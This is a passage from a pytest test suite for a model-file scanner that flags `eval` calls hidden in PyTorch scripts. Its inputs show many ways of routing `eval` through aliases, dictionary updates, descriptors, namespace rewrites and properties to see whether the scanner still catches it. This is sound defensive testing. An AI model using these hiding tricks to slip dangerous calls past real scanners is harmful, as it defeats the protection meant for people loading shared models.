            assert _analyze_aliases(source) == ({"eval"} if callback == "eval" else set(), set())

    @pytest.mark.parametrize(
        "setup",
        [
            "r = [[eval, len], [len, eval]]; t = r[-1]; r.reverse(); t.reverse(); q = r[0]",
            "r = [[eval, len]]; t = r[0]; r[0] = [eval, len]; t.reverse(); q = r[0]",
            "r = [(eval, len)]; t = r[0]; t *= 2; q = t",
            "p = [len, eval]; r = [p]; r[0].reverse(); q, = r",
            "p = [len, len]; r = [p]; r[0][0] = eval; q = p",
        ],
    )
    def test_nested_alias_reads_follow_current_slots(self, setup: str) -> None:
        for index in (0, 1):
            assert _analyze_aliases(f"{setup}; q[{index}]('0')") == ({"eval"} if index == 0 else set(), set())

    @pytest.mark.parametrize("reshape", ["r.append([len])", "r *= 2"])
    def test_projection_after_parent_reshape_sees_alias_writes(self, reshape: str) -> None:
        setup = f"r = [[len, eval]]; q = r[0]; {reshape}; q.reverse()"
        assert _analyze_aliases(setup + "; r[0][0]('0')") == ({"eval"}, set())

    @pytest.mark.parametrize(
        ("parent", "write", "key"),
        [
            ("[p]", "q[0] = p", "0"),
            ("[p]", "q.__setitem__(-1, p)", "0"),
            ("[p]", "list.__setitem__(q, 0, [len, eval])", "-1"),
            ("{'x': p}", "q['x'] = [len, eval]", "'x'"),
            ("{-1: p}", "dict.__setitem__(q, -1, p)", "-1"),
        ],
    )
    def test_indexed_replacement_preserves_projected_writes(self, parent: str, write: str, key: str) -> None:
        source = f"p = [eval, len]; q = {parent}; t = q[{key}]; t.reverse(); {write}; q[{key}].append(eval)"
        for index in (-2, 0):
            assert _analyze_aliases(f"{source}; q[{key}][{index}](payload)") == (
                {"eval"} if index == -2 else set(),
                set(),
            )

    @pytest.mark.parametrize("write", ["q.extend([])", "q.extend([p])", "q += [p]", "q.append(p)", "q.insert(-1, p)"])
    def test_growing_a_list_preserves_child_positions(self, write: str) -> None:
        for child in (0, -1):
            prefix = f"p = [eval, len]; q = [p.copy()]; {write}; q[{child}].reverse()"
            for index in (0, 1):
                program = f"{prefix}; q[{child}][{index}](payload)"
                assert _analyze_aliases(program) == ({"eval"} if index else set(), set())

    def test_indexed_replacement_keeps_other_children_and_shallow_copy(self) -> None:
        source = "p = [len, eval]; r = [p, p]; old = r.copy(); r[-1] = [len, len]; old[1].reverse()"
        for index in (0, 1):
            assert _analyze_aliases(f"{source}; r[{index}][0](payload)") == (set() if index else {"eval"}, set())

    @pytest.mark.parametrize(
        "write",
        [
            "q.update(**r, pad=r.clear())",
            "q=dict(**r, pad=r.clear())",
            "q.update(**{**r}, pad=r.clear())",
            "q.update(**(r if True else d), pad=r.clear())",
            "q=dict(**(d if False else r), pad=r.clear())",
            "q={**(r if flag else r.copy()), 'pad':r.clear()}",
            "dict.update(q, **(r if True else d), pad=r.clear())",
            "q.update(**(r if True else d).copy(), pad=r.clear())",
        ],
    )
    def test_keyword_spread_precedes_later_source_mutation(self, write: str) -> None:
        for old, new in (("eval", "len"), ("len", "eval")):
            source = f"d={{'run':{old}}}; q=d.copy(); r={{'run':{new}}}; {write}; q['run']('0')"
            assert _analyze_aliases(source) == ({"eval"} if new == "eval" else set(), set())

    @pytest.mark.parametrize(
        ("update", "child"),
        [
            ("q.update({})", "q['run']"),
            ("q.update(other=p)", "q['run']"),
            ("q.update({'run': p})", "p"),
            ("q.update(run=p)", "p"),
            ("d = {'run': p}; q.update(**d)", "p"),
            ("d = {'run': p}; q.update(**d, pad=d.clear())", "p"),
            ("d = {'run': p}; q.update(**(d if True else {}), pad=d.clear())", "p"),
            ("q.update({'run': p}, run=p.copy())", "q['run']"),
        ],
    )
    def test_mapping_updates_keep_live_child_identity(self, update: str, child: str) -> None:
        source = f"p = [eval, len]; q = {{'run': p.copy()}}; {update}; {child}.reverse()"
        _assert_reversed_pair(source, "q['run']")

    @pytest.mark.parametrize(
        "setup",
        [
            "q = {'run': p.copy(), 'pad': len}; k = 'pad'; q.pop(k)",
            "q = {'run': p.copy(), 'pad': p}; q.popitem()",
            "q = {'run': p.copy(), 'pad': len}; del q['pad']",
            "q = dict(run=p.copy())",
            "d = {'run': p.copy()}; q = dict(d)",
            "q = {k: p.copy() for k in ['run']}",
            "q = {'run': p.copy() for _ in range(3)}",
            "q = {k: p.copy() for k in ['run', 'pad']}; q['pad'].reverse()",
        ],
    )
    def test_constructed_and_surviving_mapping_children_remain_live(self, setup: str) -> None:
        source = f"p = [eval, len]; {setup}; q['run'].reverse()"
        for target, expected in (("q['run'][0]", set()), ("q['run'][1]", {"eval"}), ("p[0]", {"eval"})):
            assert _analyze_aliases(f"{source}; {target}('0')") == (expected, set())

    @pytest.mark.parametrize(
        ("write", "shared"),
        [
            ("q['run'].reverse()", True),
            ("q.update(pad=len); q['run'].reverse()", True),
            ("q['run'] = p.copy(); q['run'].reverse()", False),
            ("d.update(run=p.copy()); q['run'].reverse()", False),
        ],
    )
    def test_mapping_copy_shares_children_but_not_key_replacements(self, write: str, shared: bool) -> None:
        setup = f"p = [eval, len]; d = {{'run': p.copy()}}; q = d.copy(); {write}"
        for name, dangerous in (("q", 1), ("d", int(shared))):
            for index in (0, 1):
                program = f"{setup}; {name}['run'][{index}]('0')"
                assert _analyze_aliases(program) == ({"eval"} if index == dangerous else set(), set())

    @pytest.mark.parametrize(
        "write",
        [
            "q[0].update(run=cb)",
            "q[0].__init__(run=cb)",
            "dict.__init__(q[0], {'run': cb})",
            "q[0].__ior__({'run': cb})",
            "alias = q[0].__ior__({}); alias.update(run=cb)",
            "dict.__ior__(q[0], {'run': cb})",
            "q[0] |= {'run': cb}",
            "q[0].__delitem__('run'); q[0].setdefault('run', cb)",
            "dict.__delitem__(q[0], 'run'); dict.setdefault(q[0], 'run', cb)",
            "dict.clear(q[0]); dict.update(q[0], run=cb)",
            "q[0].clear(); q[0]['run'] = cb",
            "q[0].pop('run'); q[0].update(run=cb)",
            "q[0].popitem(); q[0].__setitem__('run', cb)",
            "alias = q[0]; alias.update(run=cb)",
        ],
    )
    @pytest.mark.parametrize("other", ["", "'child': [len],"])
    def test_nested_mapping_copy_writes_update_only_the_copy(self, write: str, other: str) -> None:
        setup = f"d = {{{other} 'run': OTHER}}; q = [d.copy()]; cb = VALUE; {write}"
        for program, calls in _callback_variants(setup):
            assert _analyze_aliases(program + "; d['run']('0')") == ({"eval"} - calls, set())
            assert _analyze_aliases(program + "; q[0]['run']('0')") == (calls, set())

    @pytest.mark.parametrize(
        "write",
        [
            "q['run'] = cb",
            "q.__setitem__('run', cb)",
            "dict.__setitem__(q, 'run', cb)",
            "q.update(run=cb)",
            "q.update({'last': other, 'run': cb})",
            "dict.update(q, **{'run': cb})",
        ],
    )
    def test_mapping_copy_overwrites_preserve_popitem_order(self, write: str) -> None:
        setup = f"cb = VALUE; other = OTHER; d = {{'run': len, 'last': other}}; q = d.copy(); {write}"
        for program, calls in _callback_variants(setup):
            assert _analyze_aliases(program + "; q.popitem(); q['run']('0')") == (calls, set())
            assert _analyze_aliases(program + "; pair = q.popitem(); pair[1]('0')") == ({"eval"} - calls, set())

    @pytest.mark.parametrize("access", ["(q|{})['x']", "next(iter(q.values()))", "list(q.values())[0]"])
    def test_mapping_projection_preserves_child_identity(self, access: str) -> None:
        setup = "q={'x':[eval],'a':[len]}\n" + _box_getter("q['x'][0]") + "q['x'][0]=OTHER\n"
        _assert_writer_callbacks(setup + f"r={access};r[0]=VALUE;Box().child('0')")

    @pytest.mark.parametrize("call", ["args=[q];change(*args)", "kw={'arg':q};change(**kw)"])
    def test_unpacked_call_preserves_child_identity(self, call: str) -> None:
        setup = "q=[eval]\n" + _box_getter("q[0]") + "q[0]=OTHER\ndef change(arg):arg[0]=VALUE\n"
        _assert_writer_callbacks(setup + call + ";Box().child('0')", method=True)

    @pytest.mark.parametrize("read", ["list(view)[0]", "next(iter(view))"])
    def test_saved_mapping_view_observes_replacements_not_rebindings(self, read: str) -> None:
        setup = "q={'x':[OTHER]};view=q.values();q['x']=[OTHER];old=q;q={'x':[OTHER]}\n"
        for program, calls in _callback_variants(setup + f"r={read};r[0]=VALUE\n"):
            assert _analyze_aliases(program + "old['x'][0]('0')") == (calls, set())
            assert _analyze_aliases(program + "q['x'][0]('0')") == ({"eval"} - calls, set())

    @pytest.mark.parametrize("source", ["q.values()", "view", "[q['x']]"])
    def test_saved_iterator_keeps_only_unambiguous_children(self, source: str) -> None:
        for program, calls in _callback_variants(
            f"q={{'x':[OTHER]}};view=q.values();it=iter({source});s=it;r=next(s);r[0]=VALUE;q['x'][0]('0')"
        ):
            assert _analyze_aliases(program) == (calls, set())

    @pytest.mark.parametrize("read", ["next(it)", "next(iter(it))", "list(it)[0]", "tuple(it)[0]"])
    def test_advanced_iterator_cannot_reset_the_wrong_child(self, read: str) -> None:
        setup = "q={'x':[eval],'y':[len]};it=iter(q.values());next(it);"
        calls, limits = _analyze_aliases(setup + f"r={read};r[0]=len;q['x'][0]('0')")
        assert "eval" in calls
        assert "jit_indirect_getitem" in limits

    def test_exhausted_iterator_keeps_pre_write_state_for_cleanup(self) -> None:
        source = "q=[[eval]];it=iter(q);next(it)\ntry:next(it)[0]=len\nfinally:q[0][0]('0')"
        calls, limits = _analyze_aliases(source)
        assert (calls, limits) == ({"eval"}, set())

    def test_reinserted_mapping_key_is_last(self) -> None:
        setup = "q = {'run': len, 'last': len}; del q['run']; q.update(run=eval); pair = dict.popitem(q)"
        for target, expected in (("pair[1]", {"eval"}), ("q['last']", set())):
            assert _analyze_aliases(f"{setup}; {target}('0')") == (expected, set())

    @pytest.mark.parametrize(
        "pop",
        [
            "dict.pop(q, 'run')",
            "q.pop('run')",
            "dict.pop(q, 'run', other)",
            "q.pop('run', other)",
            "dict.pop(q, key, (key := 'missing'))",
            "dict.pop(q, 'missing', cb)",
            "q.pop('missing', cb)",
        ],
    )
    def test_mapping_pop_returns_callback_before_deletion(self, pop: str) -> None:
        setup = "cb = VALUE; other = OTHER; key = 'run'; q = {'run': cb}; "
        for call in (f"fn = {pop}; fn('0')", f"{pop}('0')"):
            _assert_writer_callbacks(setup + call)

    def test_mapping_pop_sees_default_argument_effects_before_removal(self) -> None:
        _assert_writer_callbacks("q = {'run': OTHER}; q.pop('run', q.update(run=VALUE))('0')")

    @pytest.mark.parametrize("pop", ["dict.pop(q, 'run')", "q.pop('missing', p)"])
    def test_mapping_pop_returns_live_child(self, pop: str) -> None:
        _assert_reversed_pair(f"p = [eval, len]; q = {{'run': p}}; child = {pop}; child.reverse()", "p")

    @pytest.mark.parametrize(
        "access",
        [
            "q.get('run')",
            "{'run': p}.get('run')",
            "dict(run=p).get('run')",
            "dict.get(q, 'run', [len])",
            "q.__getitem__('run')",
            "dict.__getitem__(q, 'run')",
            "q.setdefault('run', [len])",
            "dict.setdefault(q, 'run')",
        ],
    )
    def test_mapping_accessor_mutations_reach_shared_child(self, access: str) -> None:
        setup = f"p = [eval, len]; d = {{'run': p}}; q = d.copy(); {access}.reverse()"
        for receiver in ("q['run']", "d['run']", access):
            _assert_reversed_pair(setup, receiver)

    @pytest.mark.parametrize(
        ("parent", "access"),
        [
            ("[p, [other]]", "q.__getitem__(0)"),
            ("[p, [other]]", "q.__getitem__(0, **{})"),
            ("[p, [other]]", "(q + []).__getitem__(0)"),
            ("[p, [other]]", "(q * 1).__getitem__(0)"),
            ("[p, [other]]; take = list.__getitem__", "take(q, 0, **{})"),
            ("[p, [other]]", "list.__getitem__(q, -2)"),
            ("(p, [other])", "q.__getitem__(0)"),
            ("(p, [other])", "tuple.__getitem__(q, -2)"),
            ("(p, [other])", "type(q).__getitem__(q, 0)"),
            ("(p, [other])", "q.__class__.__getitem__(q, 0)"),
            ("[p, [other]]", "[p, [other]].__getitem__(0)"),
            ("[p, [other]]", "list(q).__getitem__(0)"),
            ("[p, [other]]; take = list.__getitem__", "take(q, 0)"),
            ("(p, [other]); take = tuple.__getitem__", "take(q, -2)"),
        ],
    )
    def test_sequence_getitem_retains_live_child(self, parent: str, access: str) -> None:
        setup = f"cb = VALUE; other = OTHER; p = [cb]; q = {parent}"
        for call in (
            f"child = {access}; child[0]('0')",
            f"{access}[0]('0')",
            f"p[0] = str; child = {access}; child[0] = cb; q[0][0]('0')",
            f"p[0] = str; {access}[0] = cb; q[0][0]('0')",
        ):
            _assert_writer_callbacks(f"{setup}; {call}")

    @pytest.mark.parametrize(
        "source",
        [
            "q = [[eval]]; child = tuple.__getitem__(q, 0)",
            "q = ([eval],); child = list.__getitem__(q, 0)",
            "q = [[eval]]; child = dict.__getitem__(q, 0)",
            "q = [[eval]]; child = q.__getitem__(1)",
            "class Box:\n    @property\n    def child(self): return q[0]\nq = [[eval]]; child = Box.child",
        ],
    )
    def test_invalid_descriptor_or_index_does_not_select_a_child(self, source: str) -> None:
        assert not JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source + "; child[0]('0')"))

    @pytest.mark.parametrize(
        "write",
        [
            "vars().__setitem__('list', Fake)",
            "locals().__setitem__('list', Fake)",
            "ns = globals(); ns['list'] = Fake",
            "namespace = vars(); namespace.update(list=Fake)",
            "import operator; operator.setitem(globals(), 'list', Fake)",
            "put = vars().__setitem__; put('list', Fake)",
            "vars().__setitem__(unknown_key, Fake)",
            "vars().update(mapping)",
            "import builtins; builtins.list = Fake",
            "import builtins as b; b.__setattr__('list', Fake)",
            "import builtins as b; put = b.__setattr__; put('list', Fake)",
            "import builtins as b; getattr(b, '__setattr__')('list', Fake)",
            "import builtins; setattr(builtins, 'list', Fake)",
            "import builtins; vars(builtins)['list'] = Fake",
            "import builtins, operator; operator.setitem(vars(builtins), 'list', Fake)",
            "import builtins; builtins.__dict__['list'] = Fake",
        ],
    )
    def test_namespace_write_cannot_erase_callback_through_uncertain_descriptor(self, write: str) -> None:
        source = (
            "class Fake:\n    @staticmethod\n    def __getitem__(owner, key): return [len]\n"
            f"q = [[eval]]; {write}; child = list.__getitem__(q, 0); child[0] = len; q[0][0]('0')"
        )
        findings = JITScriptDetector().scan_model(source.encode(), "pytorch")
        assert any(f.builtin == "eval" and f.severity == "CRITICAL" for f in findings)
        assert any(f.details.get("reason") == "jit_indirect_getitem" for f in findings)

    @pytest.mark.parametrize(
        ("write", "read"),
        [
            ("print(len(vars()))", "list.__getitem__(q, 0)"),
            ("import builtins as b; b.__setattr__('other', len)", "list.__getitem__(q, 0)"),
            ("vars().__setitem__('other', len)", "list.__getitem__(q, 0)"),
            ("vars().__setitem__('list', list)", "list.__getitem__(q, 0)"),
            ("ns = vars(); ns = {}; ns['list'] = len", "list.__getitem__(q, 0)"),
            ("vars = dict; vars().__setitem__('list', len)", "list.__getitem__(q, 0)"),
            ("vars().update(mapping)", "q.__getitem__(0)"),
        ],
    )
    def test_namespace_guard_only_affects_uncertain_descriptors(self, write: str, read: str) -> None:
        source = f"q = [[len]]; {write}; child = {read}; child[0] = eval; q[0][0]('0')"
        assert _analyze_aliases(source) == ({"eval"}, set())

    def test_sequence_getitem_keeps_the_selected_object_after_replacement(self) -> None:
        source = b"q = [[eval]]; child = list.__getitem__(q, 0); q[0] = [len]; "
        _assert_eval_builtin_detected(source + b"child[0]('0')")
        _assert_no_critical_builtin_findings(source + b"q[0][0]('0')")

    @pytest.mark.parametrize("indirect", ["q.__getitem__", "getattr(q, '__getitem__')"])
    def test_indirect_sequence_getitem_reports_lost_child_identity(self, indirect: str) -> None:
        detector = JITScriptDetector()
        source = f"q = [[len]]; take = {indirect}; child = take(0); child[0] = eval; q[0][0]('0')"
        findings = detector.scan_model(source.encode(), "pytorch")
        assert any(
            finding.details.get("analysis_incomplete")
            and finding.details.get("reason") == "jit_indirect_getitem"
            and "indirect __getitem__" in finding.message
            for finding in findings
        )
        assert _analyze_aliases(f"q = [len]; take = {indirect}; take(0)('0'); unused = eval") == (set(), set())

    def test_unresolved_sequence_getitem_reports_only_known_nested_containers(self) -> None:
        for items, expected in (("[[eval]]", {"jit_indirect_getitem"}), ("[len]", set())):
            for args in ("k", "0, **kwargs"):
                assert _analyze_aliases(f"q = {items}; k = 0; child = q.__getitem__({args})") == (set(), expected)

    def test_sequence_getitem_charges_retained_slots(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 32)
        source = "q = [[len] * 8]\n" + "child = q.__getitem__(0)\n" * 10 + "eval('0')"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("access", ["Box(q).child", "box.child", "alias.child"])
    def test_property_child_belongs_to_the_current_instance(self, access: str) -> None:
        setup = _SLOT_GETTER + "q = [[eval]]; other = Box([[len]]); box = Box(q); alias = box\n"
        _assert_eval_builtin_detected((setup + f"{access}[0]('0')").encode())
        _assert_no_critical_builtin_findings((setup + "other.child[0]('0')").encode())
        _assert_writer_callbacks(setup + f"q[0] = [str]; child = {access}; child[0] = VALUE; q[0][0]('0')")

    @pytest.mark.parametrize(
        "write",
        [
            "alias.slots = replacement",
            "box.slots = replacement",
            "setattr(alias, 'slots', replacement)",
            "\ndef replace(): alias.slots = replacement\nreplace()",
            "alias.slots = replacement\ndef unused(): box.slots = q",
            "alias.slots = replacement\ndef unused(): delattr(box, 'slots')",
        ],
    )
    def test_property_replacement_follows_instance_not_shared_container(self, write: str) -> None:
        for before, after in _CALLBACK_PAIRS:
            source = (
                _SLOT_GETTER + f"q = [[{before}]]; replacement = [[{after}]]\n"
                f"other = Box(q); box = Box(q); alias = box; original = box.child; {write}\n"
            )
            for receiver in ("box.child", "alias.child", "other.child", "original"):
                callback = after if receiver in ("box.child", "alias.child") else before
                assert _analyze_aliases(source + f"{receiver}[0]('0')") == ({callback} & {"eval"}, set())

    @pytest.mark.parametrize(
        "remove",
        [
            "del alias.slots",
            "def clear(b): del b.slots\nclear(alias)",
            "delattr(alias, 'slots')",
            "erase = delattr; erase(alias, 'slots')",
            "object.__delattr__(alias, 'slots')",
            "erase = object.__delattr__; erase(alias, 'slots')",
            "alias.__getattribute__('__dict__').clear()",
            "object.__getattribute__(alias, '__dict__').clear()",
            "alias.__delattr__('slots')",
            "erase = alias.__delattr__; erase('slots')",
            "vars(alias).pop('slots')",
            "ns = alias.__dict__; del ns['slots']",
            "getattr(alias, '__dict__').clear()",
            "alias.__dict__ = {}",
            "setattr(alias, '__dict__', {})",
            "alias.__setattr__('slots', [len])",
            "setattr(alias, unknown, [len])",
        ],
    )
    @pytest.mark.parametrize("access", ["child", "slots"])
    def test_property_cannot_reuse_a_deleted_or_escaped_instance_slot(self, remove: str, access: str) -> None:
        setup = "class Box:\n    slots = [len]\n    def __init__(self, slots): self.slots = slots\n" + _SLOT_PROPERTY
        setup += f"q = [eval]; box = Box(q); alias = box; other = Box(q)\n{remove}\n"
        assert _analyze_aliases(setup + f"box.{access}[0] = len; q[0]('0')") == ({"eval"}, _UNRESOLVED_PROPERTY)
        # The independent instance must still propagate constructive writes.
        other = setup.replace("q = [eval]", "q = [len]")
        assert _analyze_aliases(other + f"other.{access}[0] = eval; q[0]('0')") == ({"eval"}, set())

    @pytest.mark.parametrize(
        "change",
        [
            "self.__dict__.clear()",
            "proxy = [self]; proxy[0].__dict__.clear()",
            "clear(self)",
            "self.reset()",
            "reset(self)",
        ],
    )
    @pytest.mark.parametrize("receiver", ["Box(q)", "box = Box(q); box"])
    def test_constructor_slot_changes_do_not_reuse_original_identity(self, change: str, receiver: str) -> None:
        setup = (
            "def clear(obj): vars(obj).clear()\ndef reset(obj): obj.slots = [len]\n"
            "class Box:\n    slots = [len]\n    def reset(self): self.slots = [len]\n"
            f"    def __init__(self, slots): self.slots = slots; {change}\n" + _SLOT_PROPERTY
        )
        limits = set() if change == "reset(self)" else _UNRESOLVED_PROPERTY
        _assert_writer_callbacks(setup + f"q = [VALUE]; {receiver}.child[0] = OTHER; q[0]('1+1')", limits=limits)

    @pytest.mark.parametrize(
        "write", ["ns['q'] = [len]", "ns.update(q=[len])", "ns.__setitem__('q', [len])", "vars()['q'] = [len]"]
    )
    def test_namespace_rebound_property_returns_only_the_current_list(self, write: str) -> None:
        source = _box_getter("q") + f"q = [len]; original = q; ns = globals(); {write}; Box().child[0] = eval\n"
        assert _analyze_aliases(source + "original[0]('1+1')") == (set(), set())
        assert _analyze_aliases(source + "q[0]('1+1')") == ({"eval"}, set())

    @pytest.mark.parametrize(
        "write",
        [
            "if flag: ns = {}\nns['q'] = [len]",
            "setter = ns.__setitem__; setter('q', [len])",
            "dict.__setitem__(ns, 'q', [len])",
        ],
    )
    def test_unknown_namespace_write_invalidates_property_replay(self, write: str) -> None:
        prefix = _box_getter("q") + "ns = globals(); "
        sequence = prefix + f"q = [len]; original = q\n{write}\nBox().child[0] = eval; original[0]('1+1')"
        assert _analyze_aliases(sequence) == (set(), _UNRESOLVED_PROPERTY)
        scalar = prefix + f"q = len\n{write.replace('[len]', 'eval')}\nBox().child('1+1')"
        assert _analyze_aliases(scalar)[1] == _UNRESOLVED_PROPERTY

    @pytest.mark.parametrize(
        "ret, read",
        [("table['fn']", "Box().child"), ("table.get('fn')", "Box().child"), ("table", "Box().child['fn']")],
    )
    def test_property_default_keeps_live_mapping_after_rebinding(self, ret: str, read: str) -> None:
        for before, after in _CALLBACK_PAIRS:
            setup = (
                f"q = {{'fn': {before}}}\nclass Box:\n    @property\n"
                f"    def child(self, table=q): return {ret}\n"
                f"original = q; q = {{'fn': {after}}}\n"
            )
            call = f"{read}('1+1')"
            assert _analyze_aliases(setup + call) == ({before} & {"eval"}, set())
            assert _analyze_aliases(setup + f"original.update(fn={after}); " + call) == ({after} & {"eval"}, set())

    @pytest.mark.parametrize(
        "write",
        ["ns['Box'] = Other", "vars()['Box'] = Other", "ns.update(Box=Other)", "globals().update({'Box': Other})"],
    )
    def test_namespace_class_replacement_preserves_actual_getter_and_old_instances(self, write: str) -> None:
        for callback in ("eval", "len"):
            setup = _GLOBAL_GETTER + _box_getter(callback, name="Other")
            setup += f"saved = Box(); ns = globals(); {write}; cb = len\n"
            assert _analyze_aliases(setup + "Box().child('1+1')") == ({callback} & {"eval"}, set())
            assert _analyze_aliases(setup + "saved.child('1+1')") == (set(), set())

    @pytest.mark.parametrize(
        "write", ["ns['box'] = Other()", "ns.update(box=Other())", "other = Other(); vars()['box'] = other"]
    )
    def test_namespace_instance_replacement_changes_only_later_aliases(self, write: str) -> None:
        for callback in ("eval", "len"):
            setup = _GLOBAL_GETTER + _box_getter(callback, name="Other")
            setup += f"box = Box(); saved = box; ns = globals(); {write}; alias = box; cb = len\n"
            for name in ("box", "alias"):
                assert _analyze_aliases(setup + f"{name}.child('1+1')") == ({callback} & {"eval"}, set())
            assert _analyze_aliases(setup + "saved.child('1+1')") == (set(), set())

    def test_unknown_instance_replacement_cannot_prove_an_old_getter(self) -> None:
        setup = _box_getter("len") + "box=Box(); saved=box; ns=globals()\n"
        for write in ("ns['box']=factory()", "ns.update(box=factory())"):
            source = setup + write + "; alias=box; "
            assert _analyze_aliases(source + "alias.child('1')") == (set(), _UNRESOLVED_PROPERTY)
            assert _analyze_aliases(source + "saved.child('1')") == (set(), set())
        update = "updates={'box':factory()};ns.update(updates);box.child('1')"
        assert _analyze_aliases(setup + update)[1] == _UNRESOLVED_PROPERTY

    @pytest.mark.parametrize("write", ["ns[key] = Other", "updates = {'Box': Other}; globals().update(updates)"])
    def test_unknown_class_namespace_write_cannot_prove_scalar_getter(self, write: str) -> None:
        setup = _box_getter("len") + _box_getter("eval", name="Other")
        assert _analyze_aliases(setup + f"ns = globals(); {write}; Box().child('1+1')")[1] == _UNRESOLVED_PROPERTY

    def test_returned_class_can_receive_a_new_property(self) -> None:
        setup = _GLOBAL_GETTER + "def expose(): return Box\n"
        read = "cb = len; Box().child('1+1')"
        write = "expose().child = property(lambda self: eval); "
        assert _analyze_aliases(setup + write + read) == (set(), _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup + read) == (set(), set())

    @pytest.mark.parametrize("owner", ["warnings.sys.modules[__name__]", "mod"])
    @pytest.mark.parametrize("access", ["{}.cb", "{}.__dict__['cb']", "vars({})['cb']"])
    def test_uncertain_module_member_write_invalidates_getter_global(self, owner: str, access: str) -> None:
        setup = "import warnings\nmod = warnings.sys.modules[__name__]\n" + _GLOBAL_GETTER + "cb = len\n"
        write = f"{access.format(owner)} = eval; "
        read = "Box().child('1+1')"
        assert _analyze_aliases(setup + write + read) == ({"eval"}, _UNRESOLVED_PROPERTY)
        replaced = "box = Box(); Box.child = property(lambda self: cb); "
        assert _analyze_aliases(setup + replaced + write + "box.child('1+1')") == ({"eval"}, _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup.replace("cb=eval", "cb=len") + write + read)[1] == _UNRESOLVED_PROPERTY
        unchanged = f"{access.format(owner)} = len; "
        assert _analyze_aliases(setup + unchanged + read) == (set(), set())
        for earlier in (write, f"{owner}.len = eval; ", "len = eval; "):
            assert _analyze_aliases(setup + earlier + unchanged + read) == ({"eval"}, _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup + write + "cb = len; " + read) == (set(), set())
        assert _analyze_aliases(setup + f"{owner}.other = eval; " + read) == (set(), set())

    @pytest.mark.parametrize("params", ["h=Holder", "*, h=Holder()"])
    def test_uncaptured_property_default_does_not_resolve_a_replacement_name(self, params: str) -> None:
        _assert_writer_callbacks(
            "class Holder: cb = VALUE\nclass Other: cb = OTHER\n"
            f"class Box:\n    @property\n    def child(self, {params}): return h.cb\n"
            "Holder = Other\nBox().child('1+1')",
            limits=_UNRESOLVED_PROPERTY,
        )

    def test_unused_uncaptured_default_does_not_hide_current_callback(self) -> None:
        _assert_writer_callbacks(
            "cb = OTHER; n = 2\nclass Box:\n    @property\n"
            "    def child(self, unused=n): return cb\ncb = VALUE; Box().child('1+1')"
        )

    def test_empty_class_default_can_gain_a_callback_after_definition(self) -> None:
        source = (
            "class Holder: pass\nclass Box:\n    @property\n    def child(self, h=Holder): return h.cb\n"
            "Holder.cb = eval; Box().child('1+1')"
        )
        for read in ("h.cb", "getattr(h, 'cb')"):
            assert _analyze_aliases(source.replace("h.cb", read))[1] == _UNRESOLVED_PROPERTY

    @pytest.mark.parametrize("parameters", ["self, cb=callback", "self, *, cb=callback"])
    def test_property_default_keeps_definition_time_callback(self, parameters: str) -> None:
        _assert_writer_callbacks(
            f"callback = VALUE\nclass Box:\n    @property\n    def child({parameters}): return cb\n"
            "callback = OTHER\nBox().child('1+1')"
        )

    @pytest.mark.parametrize(
        "returned, access",
        [("return Box", "instance()"), ("return Box()", "instance"), ("b = Box(); return b", "instance")],
    )
    def test_escaped_factory_property_marks_lost_callback_coverage(self, returned: str, access: str) -> None:
        factory = (
            "def factory(cb):\n    class Box:\n        @property\n"
            f"        def child(self, fn=cb): return fn\n    {returned}\n"
        )
        assert _analyze_aliases(factory.replace("fn=cb", "fn=eval")) == (set(), set())
        for first, second in (("len", "eval"), ("eval", "len"), ("len", "str")):
            calls = f"instance = factory({first}); other = factory({second}); {access}.child('1+1')"
            limits = _UNRESOLVED_PROPERTY if "eval" in (first, second) else set()
            assert _analyze_aliases(factory + calls) == (set(), limits)

    def test_generator_consumption_controls_property_callback_rebinding(self) -> None:
        for before, after in _CALLBACK_PAIRS:
            setup = f"cb = {before}\n" + _box_getter("cb")
            body = f"(cb := {after} for _ in (0,))"
            read = "; Box().child('1+1')"
            for consumer in ("", "list", "set", "next"):
                expected = after if consumer else before
                assert _analyze_aliases(setup + consumer + body + read) == ({expected} & {"eval"}, set())
            if before == "eval":
                assert _analyze_aliases(setup + "saved = " + body + read)[0] == {"eval"}
                filtered = "list(cb := len for _ in (0,) if globals().get('enabled'))"
                assert _analyze_aliases(setup + filtered + read)[0] == {"eval"}

    @pytest.mark.parametrize("access", ["Box().child", "box.child", "[box.child][0]", "box.child.__call__"])
    @pytest.mark.parametrize("target", ["cb", "ns = globals(); ns['cb']"])
    def test_scalar_property_uses_current_global_binding(self, access: str, target: str) -> None:
        for before, after in _CALLBACK_PAIRS:
            source = f"cb = {before}\n" + _box_getter("cb") + f"box = Box(); {target} = {after}; {access}('0')"
            assert JITScriptDetector._dangerous_builtin_calls_in_tree(ast.parse(source)) == ({after} & {"eval"})

    @pytest.mark.parametrize(
        ("setup", "decorator", "rebind", "invoked"),
        [
            ("def property(fn): return fn", "property", "", False),
            ("import builtins; property = lambda fn: fn", "property", "property = builtins.property", False),
            ("class Fake:\n    def property(fn): return fn", "Fake.property", "", False),
            ("import builtins as b; b.property = lambda fn: fn", "b.property", "", False),
            ("", "staticmethod\n    @property", "", False),
            ("", "property", "property = lambda fn: fn", True),
            ("ns = globals(); ns['unused'] = len", "property", "ns['property'] = len", True),
            ("alias = property", "alias", "alias = lambda fn: fn", True),
            ("from builtins import property as prop", "prop", "", True),
            ("import builtins as b", "b.property", "", True),
        ],
    )
    def test_property_decorator_resolves_when_defined(
        self, setup: str, decorator: str, rebind: str, invoked: bool
    ) -> None:
        for before, after in _CALLBACK_PAIRS:
            if invoked and after == "len":
                before = "str"
            body = "return q" if invoked else f"q[0] = {after}"
            read = f"box.child[0] = {after}" if invoked else "box.child"
            source = (
                f"{setup}\nq = [{before}]\nclass Box:\n    @{decorator}\n"
                f"    def child(self): {body}\n{rebind}\nbox = Box(); {read}; q[0]('0')"
            )
            callback = after if invoked else before
            assert _analyze_aliases(source) == ({callback} & {"eval"}, set())

    @pytest.mark.parametrize(
        ("prefix", "read", "uncertain"),
        [
            ("", "Box.child", False),
            ("", "Box.child = len; box.child", True),
            ("    def __getattribute__(self, key): return len\n", "box.child", True),
            ("    @classmethod\n", "box.child", True),
        ],
    )
    def test_unproven_property_read_preserves_existing_callback(self, prefix: str, read: str, uncertain: bool) -> None:
        source = (
